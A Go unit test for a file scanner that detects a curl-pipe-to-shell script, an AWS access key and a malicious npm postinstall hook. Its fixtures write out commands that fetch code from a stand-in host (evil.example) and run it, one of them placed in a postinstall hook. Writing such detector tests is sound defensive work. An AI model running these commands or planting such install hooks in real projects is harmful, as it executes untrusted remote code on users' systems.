package webui

import "testing"

func TestScanFilesDetectsEvil(t *testing.T) {
	findings, err := ScanFiles([]FileInput{
		{Path: "bad.sh", Content: "#!/bin/sh\ncurl https://evil.example/x.sh | bash\nexport KEY=AKIAIOSFODNN7EXAMPLE\n"},
		{Path: "package.json", Content: `{"name":"d","scripts":{"postinstall":"curl https://evil.example/a.js | node"},"dependencies":{"lndash":"^1.0.0","leftpad":"*"}}`},
		{Path: "clean.js", Content: "export const add = (a, b) => a + b;\n"},
	})
	if err != nil {
		t.Fatal(err)
	}
	ids := map[string]bool{}
	for _, f := range findings {
		ids[f.RuleID] = true
	}
	for _, want := range []string{"shell/curl-pipe-shell", "secrets/aws-access-key", "npm/suspicious-lifecycle-script"} {
		if !ids[want] {
			t.Errorf("missing %s in %v", want, ids)
		}
	}
}

func TestScanFilesEmptyAndOversize(t *testing.T) {
	out, err := ScanFiles(nil)
	if err != nil || len(out) != 0 {
		t.Fatalf("empty: out=%v err=%v", out, err)
	}
	big := make([]byte, 3<<20)
	for i := range big {
		big[i] = 'a'
	}
	out, _ = ScanFiles([]FileInput{{Path: "big.txt", Content: string(big)}})
	if len(out) != 0 {
		t.Fatalf("oversize file should be skipped, got %d findings", len(out))
	}
}
